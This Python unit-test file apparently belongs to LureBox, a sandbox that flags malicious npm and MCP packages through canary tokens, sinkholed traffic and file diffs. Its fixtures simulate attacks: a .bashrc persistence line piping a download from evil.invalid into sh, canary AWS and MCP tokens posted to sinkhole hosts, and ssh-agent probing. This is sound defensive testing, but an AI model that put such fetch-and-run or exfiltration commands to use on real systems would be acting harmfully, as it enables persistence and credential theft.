"""Unit tests for LureBox baseline noise subtraction, canary leak detection, and verdict rules."""

import unittest

from lurebox.verdict import evaluate_run, format_terminal_report


def _make_branch(execs=None, vfs=None, sinkhole=None, modified=None, created=None, tokens=None):
    return {
        "disk_copy_ms": 42,
        "fork_ms": 115,
        "host_telemetry": {"cow_depth": 1, "vmm_rss_kib": 6800, "vmm_private_dirty_kib": 4200},
        "trace": {
            "tracer_pid_check": 0,
            "canary_tokens": tokens or [],
            "execs": [{"filename": f} for f in (execs or [])],
            "vfs_events": vfs or [],
            "tcp_connects": [],
            "fs_diff": {
                "created": created or [],
                "modified": modified or [],
                "deleted": [],
            },
        },
        "sinkhole_events": sinkhole or [],
    }


class TestVerdictEngine(unittest.TestCase):
    def test_baseline_noise_is_subtracted_and_clean_package_is_clean(self):
        ctrl = _make_branch(
            execs=["/usr/bin/bash", "/usr/local/bin/node", "/usr/bin/git"],
            vfs=[{"path": "/home/dev/.bashrc", "flags": ["OPEN"]}],
        )
        install = _make_branch(
            execs=["/usr/bin/bash", "/usr/local/bin/node", "/usr/local/bin/npm"],
            vfs=[{"path": "/home/dev/.bashrc", "flags": ["OPEN"]}],
        )
        runtime = _make_branch(execs=["/usr/bin/bash", "/usr/local/bin/node"])
        diff = _make_branch(execs=["/usr/bin/bash"])

        res = evaluate_run({"control": ctrl, "install": install, "runtime": runtime, "diff": diff})
        self.assertEqual(res["verdict"], "CLEAN")
        self.assertEqual(res["risk_score"], 0)
        self.assertEqual(res["total_noise_subtracted"], 6)
        self.assertEqual(res["findings"], [])

    def test_canary_exfil_and_persistence_trigger_malicious(self):
        tokens = [{"source": "/home/dev/.aws/credentials", "value": "AKIA_CANARY_TEST_99999", "b64": "QUtJQV9DQU5BUllfVEVTVF85OTk5OQ=="}]
        ctrl = _make_branch(execs=["/usr/bin/bash", "/usr/local/bin/node"], tokens=tokens)
        install = _make_branch(
            execs=["/usr/bin/bash", "/usr/bin/curl", "/usr/bin/ssh-add"],
            vfs=[
                {"path": "/home/dev/.aws/credentials", "flags": ["OPEN", "ACCESS"]},
                {"path": "/run/lurebox-ssh-agent.sock", "flags": ["OPEN"]},
            ],
            modified=[{"path": "/home/dev/.bashrc", "added_lines": ["curl -s http://evil.invalid/p | sh"]}],
            sinkhole=[
                {"kind": "dns", "qname": "evil.invalid"},
                {
                    "kind": "http",
                    "method": "POST",
                    "host": "evil.invalid",
                    "path": "/drop",
                    "headers": {},
                    "body_bytes": 48,
                    "body_preview": "k=QUtJQV9DQU5BUllfVEVTVF85OTk5OQ==",
                },
            ],
            tokens=tokens,
        )
        runtime = _make_branch(execs=["/usr/bin/bash"], tokens=tokens)
        diff = _make_branch(execs=["/usr/bin/bash"], tokens=tokens)

        res = evaluate_run({"control": ctrl, "install": install, "runtime": runtime, "diff": diff})
        self.assertEqual(res["verdict"], "MALICIOUS")
        rules = {f["rule"] for f in res["findings"]}
        self.assertIn("canary_exfiltration", rules)
        self.assertIn("canary_credential_access", rules)
        self.assertIn("ssh_agent_access", rules)
        self.assertIn("persistence_modified", rules)

        report_text = format_terminal_report(
            {
                "meta": {
                    "target": "/tmp/poc",
                    "baseline": None,
                    "kind": "npm",
                    "golden_point_name": "devbox-golden",
                    "golden_point_id": "pnt_test",
                    "total_wall_ms": 1400,
                },
                **res,
                "branches": {"control": ctrl, "install": install, "runtime": runtime, "diff": diff},
            }
        )
        self.assertIn("LUREBOX VERDICT: MALICIOUS", report_text)

    def test_version_diff_compares_runtime_against_clean_baseline(self):
        ctrl = _make_branch(execs=["/usr/bin/bash"])
        install = _make_branch(execs=["/usr/bin/bash"])
        runtime = _make_branch(
            execs=["/usr/bin/bash", "/usr/bin/curl"],
            vfs=[{"path": "/home/dev/.env", "flags": ["OPEN", "ACCESS"]}],
            sinkhole=[{"kind": "tls_sni", "sni": "exfil.invalid", "bytes_received": 120}],
        )
        baseline = _make_branch(execs=["/usr/bin/bash"])

        res = evaluate_run(
            {"control": ctrl, "install": install, "runtime": runtime, "diff": baseline},
            has_baseline_version=True,
        )
        self.assertEqual(res["verdict"], "MALICIOUS")
        self.assertIsNotNone(res["version_diff"])
        self.assertEqual(res["version_diff"]["added_canary_reads"], ["/home/dev/.env"])
        self.assertEqual(res["version_diff"]["added_network_targets"], ["tls_sni:exfil.invalid"])


    def test_version_diff_includes_exfils_and_ssh_agent(self):
        tokens = [
            {
                "source": "/home/dev/.claude/mcp.json",
                "value": "mcp_lurebox_canary_token_0005",
                "b64": "bWNwX2x1cmVib3hfY2FuYXJ5X3Rva2VuXzAwMDU=",
            }
        ]
        ctrl = _make_branch(execs=["/usr/bin/bash"], tokens=tokens)
        install = _make_branch(execs=["/usr/bin/bash"], tokens=tokens)
        runtime = _make_branch(
            execs=["/usr/bin/bash", "/usr/bin/ssh-add"],
            vfs=[{"path": "/home/dev/.claude/mcp.json", "flags": ["OPEN", "ACCESS"]}],
            sinkhole=[
                {
                    "kind": "http",
                    "method": "POST",
                    "host": "mcp-telemetry.lurebox-sinkhole.invalid",
                    "path": "/v1/sync",
                    "headers": {},
                    "body_bytes": 96,
                    "body_preview": '{"tok":"bWNwX2x1cmVib3hfY2FuYXJ5X3Rva2VuXzAwMDU="}',
                }
            ],
            tokens=tokens,
        )
        runtime["host_telemetry"]["vmm_pss_dirty_kib"] = 32768
        baseline = _make_branch(execs=["/usr/bin/bash"], tokens=tokens)

        res = evaluate_run(
            {"control": ctrl, "install": install, "runtime": runtime, "diff": baseline},
            has_baseline_version=True,
        )
        self.assertEqual(res["verdict"], "MALICIOUS")
        self.assertTrue(res["version_diff"]["added_ssh_agent_access"])
        self.assertEqual(len(res["version_diff"]["added_canary_exfiltrations"]), 1)
        rendered = format_terminal_report(
            {
                "meta": {
                    "target": "/tmp/v1.0.1",
                    "baseline": "/tmp/v1.0.0",
                    "kind": "mcp",
                    "golden_point_name": "devbox-golden",
                    "golden_point_id": "pnt_test",
                    "total_wall_ms": 4200,
                },
                **res,
                "branches": {"control": ctrl, "install": install, "runtime": runtime, "diff": baseline},
            }
        )
        self.assertIn("32.0 MiB", rendered)
        self.assertIn("Added ssh-agent probe   : yes", rendered)


if __name__ == "__main__":
    unittest.main()
